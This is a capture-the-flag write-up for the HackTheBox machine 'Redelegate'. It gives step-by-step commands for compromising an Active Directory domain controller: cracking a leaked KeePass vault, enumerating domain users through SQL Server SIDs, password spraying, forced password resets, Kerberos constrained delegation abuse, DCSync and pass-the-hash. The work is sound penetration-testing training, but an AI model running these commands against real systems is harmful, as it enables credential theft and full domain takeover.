# HTB: Redelegate 

**Difficulty:** Hard
**OS:** Windows
**IP:** 10.129.234.50
**Domain / DC:** redelegate.vl / DC.redelegate.vl

## Synopsis

Redelegate is a Windows Active Directory machine built entirely around credential reuse and Kerberos delegation abuse. Anonymous FTP access leaks a KeePass vault, which supplies credentials for a low-privilege SQL Server login. That login is used purely as an enumeration oracle to pull real domain usernames out of Active Directory via SID brute-forcing, which then enables a successful password spray. From there, BloodHound reveals a chain of ACL abuses — `ForceChangePassword` and `GenericAll` over a computer object — culminating in a classic (non-resource-based) Constrained Delegation attack that lets us impersonate a Domain Admin and DCSync the domain, recovering the Administrator hash.

## Recon / Enumeration

An `nmap` scan shows a full Windows AD Domain Controller profile: Kerberos (88), LDAP (389), SMB (445), the SQL Server-related ports, plus FTP open — unusual for a DC and worth checking first.

```bash
nmap -sC -sV -p- 10.129.234.50
```

FTP allows anonymous login:
```bash
ftp 10.129.234.50
```
Three files are available on the share: `CyberAudit.txt`, `TrainingAgenda.txt`, and `Shared.kdbx` — a KeePass password database.

## Foothold

`Shared.kdbx` was cracked against a custom wordlist built around the organization's seasonal naming convention (season + year + special character), recovering the master password on the first attempt:

```bash
keepass2john Shared.kdbx > shared.hash
john --wordlist=season_wordlist.txt shared.hash
```

The vault's master password unlocked it to reveal one entry of interest, `SQL Guest Access`:
```bash
keepassxc-cli show Shared.kdbx "IT/SQL Guest Access" -s
```
This returned a SQL Server-native login: `SQLGuest`.

### SID enumeration via SQL Server

Connecting with `SQLGuest` confirms only guest-level SQL permissions (`CONNECT SQL`, `VIEW ANY DATABASE` — no `sysadmin`):
```bash
impacket-mssqlclient SQLGuest:'<password>'@10.129.234.50
```

Rather than stop there, SQL Server's public `SUSER_SID()`/`SUSER_SNAME()` functions were used to enumerate real domain accounts. Since this SQL instance runs on the DC itself, these functions resolve names and SIDs against the live domain, even for a guest login — bypassing the fact that `sys.server_principals` is locked down for this account.

A known domain SID was obtained first:
```sql
SELECT master.sys.fn_varbintohexstr(SUSER_SID('REDELEGATE\Administrator'));
```
This yields the domain's fixed header, its unique domain identifier, and the well-known Administrator RID (500) in little-endian form. Keeping the domain identifier fixed and iterating the RID lets arbitrary account names be resolved:
```sql
SELECT SUSER_SNAME(0x010500000000000515000000a185deefb22433798d8e847a<RID-hex-LE>);
```

Scripting this across a range of RIDs (automated by generating one query per RID and piping them into the SQL client) revealed a set of real domain users, including `Christine.Flanders`, `Marie.Curie`, `Helen.Frost`, `Michael.Pontiac`, `Mallory.Roberts`, `James.Dinkleberg`, `Ryan.Cooper`, and the service account `sql_svc`.

### Password spray

Password reuse between the shared KeePass vault and domain accounts was tested with the same seasonal wordlist:
```bash
netexec smb 10.129.234.50 -u users.txt -p pass.txt
```
This returned one valid credential: `Marie.Curie`.

## BloodHound and ACL abuse

A BloodHound collection was run with `Marie.Curie`'s credentials:
```bash
bloodhound-python -u 'Marie.Curie' -p '<password>' -d redelegate.vl -ns 10.129.234.50 -c All
```

This revealed `Marie.Curie` is a member of the `Helpdesk` group, which holds `ForceChangePassword` rights over six accounts, including `sql_svc`, `Helen.Frost`, `Michael.Pontiac`, `Christine.Flanders`, `James.Dinkleberg`, and `Guest`.

**Dead end — sql_svc:** `sql_svc` was reset first as the most promising-looking target (a service account commonly carries extra privileges):
```bash
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Marie.Curie -p '<password>' set password sql_svc '<newpass>'
```
However, `sql_svc` had no WinRM access, no `sysadmin` rights inside SQL Server even when authenticated as a Windows login, and BloodHound's Outbound Object Control panel showed it controls nothing (0 outbound edges). This path was abandoned.

**The real pivot — Helen.Frost:** checking the remaining `Helpdesk`-controlled accounts found `Helen.Frost`, a member of the `IT` group, which holds `GenericAll` over the computer object `FS01$`:
```bash
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Marie.Curie -p '<password>' set password Helen.Frost '<newpass>'
netexec winrm 10.129.234.50 -u Helen.Frost -p '<newpass>'
evil-winrm -i 10.129.234.50 -u Helen.Frost -p '<newpass>'
```
User flag retrieved at `C:\Users\Helen.Frost\Desktop\user.txt`. `whoami /all` confirms `SeMachineAccountPrivilege` and `SeEnableDelegationPrivilege` — both directly relevant to a delegation-based attack.

## Privilege Escalation — Constrained Delegation

With full control (`GenericAll`) over `FS01$`, its password was reset directly:
```bash
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Helen.Frost -p '<password>' set password 'FS01$' 'Computer123!'
```

**Dead end — unreachable FS01 host:** the DNS record for `FS01.redelegate.vl` resolved to an address outside the target's own subnet, and a port scan against it showed everything filtered. This was initially treated as a possible live second host, but was in fact irrelevant — the attack targets the DC directly through Kerberos delegation, not `FS01` as a network host.

The DC's own registered SPNs were checked to get an exact match for the delegation target:
```bash
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Helen.Frost -p '<password>' get object 'DC$' --attr servicePrincipalName
```

`msDS-AllowedToDelegateTo` was set on `FS01$`, targeting LDAP on the DC (chosen because LDAP access as a privileged user enables DCSync):
```bash
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Helen.Frost -p '<password>' set object 'FS01$' msDS-AllowedToDelegateTo -v 'ldap/dc.redelegate.vl'
```

**Dead end — SPN case mismatch:** an initial attempt using `ldap/DC.redelegate.vl` (capitalized) caused the later ticket request to fail; the exact lowercase form registered on the DC had to be used instead.

The `TRUSTED_TO_AUTH_FOR_DELEGATION` flag was added to `FS01$`'s `userAccountControl` to enable protocol transition (impersonating a user without needing their credentials):
```bash
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Helen.Frost -p '<password>' get object 'FS01$' --attr userAccountControl
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Helen.Frost -p '<password>' set object 'FS01$' userAccountControl -v 16781312 --raw
```

A service ticket was then requested, impersonating Administrator:
```bash
impacket-getST -spn 'ldap/dc.redelegate.vl' -impersonate Administrator -dc-ip 10.129.234.50 redelegate.vl/'FS01$':'Computer123!'
```

**Dead end — clock skew:** this initially failed with `KRB_AP_ERR_SKEW`, resolved by syncing the local clock with the DC:
```bash
sudo ntpdate -u 10.129.234.50
```

**Dead end — NOT_DELEGATED on Administrator:** even after fixing the clock, the request failed with `KDC_ERR_BADOPTION`. Checking `Administrator`'s `userAccountControl` revealed the `NOT_DELEGATED` flag ("account is sensitive and cannot be delegated") — a hard block regardless of configuration on `FS01$`:
```bash
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Helen.Frost -p '<password>' get object 'Administrator' --attr userAccountControl
```

A different, unprotected high-privilege target was identified instead — `Ryan.Cooper`, confirmed as a genuine `Domain Admins` member with no delegation restriction:
```bash
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Helen.Frost -p '<password>' get object 'Ryan.Cooper' --attr userAccountControl
bloodyAD --host 10.129.234.50 -d redelegate.vl -u Helen.Frost -p '<password>' get object 'Ryan.Cooper' --attr memberOf
```

The ticket request succeeded impersonating him instead:
```bash
impacket-getST -spn 'ldap/dc.redelegate.vl' -impersonate Ryan.Cooper -dc-ip 10.129.234.50 redelegate.vl/'FS01$':'Computer123!'
```

### DCSync and Pass-the-Hash

```bash
export KRB5CCNAME=Ryan.Cooper@ldap_dc.redelegate.vl@REDELEGATE.VL.ccache
impacket-secretsdump -k -no-pass -dc-ip 10.129.234.50 -target-ip 10.129.234.50 redelegate.vl/Ryan.Cooper@dc.redelegate.vl -just-dc-user Administrator
```

This recovered the Administrator NTLM hash, used directly via Pass-the-Hash:
```bash
evil-winrm -i 10.129.234.50 -u Administrator -H <ntlm-hash>
```
Root flag retrieved at `C:\Users\Administrator\Desktop\root.txt`.

## Summary of the chain

1. Anonymous FTP access leaks a KeePass database (`Shared.kdbx`).
2. The vault is cracked, yielding `SQLGuest` SQL Server credentials.
3. `SUSER_SID()`/`SUSER_SNAME()` on the SQL instance (running on the DC) enumerate real domain usernames via SID brute-forcing, bypassing restricted LDAP/SMB visibility.
4. Password spraying the vault's password pattern against the enumerated usernames yields valid credentials for `Marie.Curie`.
5. BloodHound reveals `Marie.Curie` → `Helpdesk` group → `ForceChangePassword` over several accounts.
6. `sql_svc` is reset but proves to be a dead end (no outbound control, no elevated access).
7. `Helen.Frost` is reset instead, granting WinRM access and the user flag.
8. `Helen.Frost` → `IT` group → `GenericAll` over computer object `FS01$`, combined with her `SeEnableDelegationPrivilege`.
9. `FS01$`'s password is reset, and it's configured for classic Constrained Delegation to LDAP on the DC, with protocol transition enabled.
10. Impersonating the built-in Administrator fails due to the `NOT_DELEGATED` flag; impersonating `Ryan.Cooper` (a genuine, unprotected Domain Admin) succeeds instead.
11. The resulting LDAP ticket is used to DCSync the Administrator hash, which is used via Pass-the-Hash to retrieve the root flag.

## Lessons learned

- Anonymous FTP/SMB access is worth checking first on every box — low effort, frequently rewarding.
- A low-privilege SQL Server login should never be dismissed outright; `SUSER_SID()`/`SUSER_SNAME()` can enumerate domain accounts even under guest-level access, when the SQL instance runs on a Domain Controller.
- Password reuse across a leaked credential store and real domain accounts is common and should always be tested via spraying before building new wordlists.
- BloodHound's Outbound Object Control panel is essential before committing to a target — a tempting account (like a named service account) can still be a complete dead end if it controls nothing further.
- `whoami /all`'s privilege list can directly reveal which advanced attack techniques are available (`SeEnableDelegationPrivilege` → delegation attacks, `SeMachineAccountPrivilege` → computer account creation).
- Classic Constrained Delegation configuration lives on the delegating account (`msDS-AllowedToDelegateTo`), unlike Resource-Based Constrained Delegation, which lives on the target.
- SPN strings must match exactly (including case) against what's actually registered on the target service's account.
- Kerberos is highly time-sensitive; always verify clock sync with the KDC before troubleshooting ticket errors further.
- Delegation targets can be hardened individually via the `NOT_DELEGATED` flag — if a high-value account can't be impersonated, look for other privileged-but-unprotected accounts instead.
